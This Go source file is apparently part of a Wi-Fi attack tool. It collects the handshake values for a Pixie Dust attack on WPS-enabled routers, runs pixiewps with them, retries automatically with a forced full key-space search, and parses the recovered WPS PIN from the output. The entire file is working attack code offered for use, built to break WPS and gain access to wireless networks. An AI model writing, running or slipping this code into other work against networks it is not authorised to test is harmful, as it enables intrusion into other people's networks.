// Package pixie stores Pixie Dust attack data and runs the pixiewps utility.
package pixie

import (
	"fmt"
	"os/exec"
	"strings"
)

// Data holds values collected for a Pixie Dust attack.
type Data struct {
	PKE     string
	PKR     string
	EHash1  string
	EHash2  string
	AuthKey string
	ENonce  string
}

// Clear resets all fields.
func (d *Data) Clear() { *d = Data{} }

// GotAll reports whether all required fields are present.
func (d *Data) GotAll() bool {
	return d.PKE != "" && d.PKR != "" && d.ENonce != "" &&
		d.AuthKey != "" && d.EHash1 != "" && d.EHash2 != ""
}

// Cmd builds the argument list for running pixiewps.
func (d *Data) Cmd(fullRange bool) []string {
	args := []string{
		"--pke", d.PKE,
		"--pkr", d.PKR,
		"--e-hash1", d.EHash1,
		"--e-hash2", d.EHash2,
		"--authkey", d.AuthKey,
		"--e-nonce", d.ENonce,
	}
	if fullRange {
		args = append(args, "--force")
	}
	return args
}

// Run executes pixiewps and returns the recovered PIN. When the quick run finds
// nothing and the caller did not already request the full range, it retries once
// with --force (exhaustive key-space search), which can recover PINs whose seed
// falls outside the fast window.
func (d *Data) Run(showcmd, fullRange bool) (string, bool) {
	if _, err := exec.LookPath("pixiewps"); err != nil {
		fmt.Println("pixiewps not found in PATH — install it to use Pixie Dust " +
			"(https://github.com/wiire-a/pixiewps)")
		return "", false
	}
	if pin, ok := d.runOnce(showcmd, fullRange); ok {
		return pin, true
	}
	if !fullRange {
		fmt.Println("Pixiewps found nothing — retrying with --force (full key-space search)…")
		return d.runOnce(showcmd, true)
	}
	return "", false
}

// runOnce runs pixiewps a single time and parses the recovered PIN.
func (d *Data) runOnce(showcmd, fullRange bool) (string, bool) {
	args := d.Cmd(fullRange)
	if showcmd {
		fmt.Println("pixiewps " + strings.Join(args, " "))
	}
	cmd := exec.Command("pixiewps", args...)
	out, err := cmd.CombinedOutput()
	fmt.Println(string(out))
	if err != nil {
		// A non-zero exit (no PIN found) is normal; anything else is a real
		// execution problem worth surfacing.
		if _, isExit := err.(*exec.ExitError); !isExit {
			fmt.Printf("pixiewps failed to run: %v\n", err)
			return "", false
		}
	}
	if cmd.ProcessState != nil && cmd.ProcessState.ExitCode() == 0 {
		for _, line := range strings.Split(string(out), "\n") {
			if strings.Contains(line, "[+]") && strings.Contains(line, "WPS pin") {
				parts := strings.Split(line, ":")
				pin := strings.TrimSpace(parts[len(parts)-1])
				if pin == "<empty>" {
					pin = "''"
				}
				if pin != "" {
					return pin, true
				}
			}
		}
	}
	return "", false
}
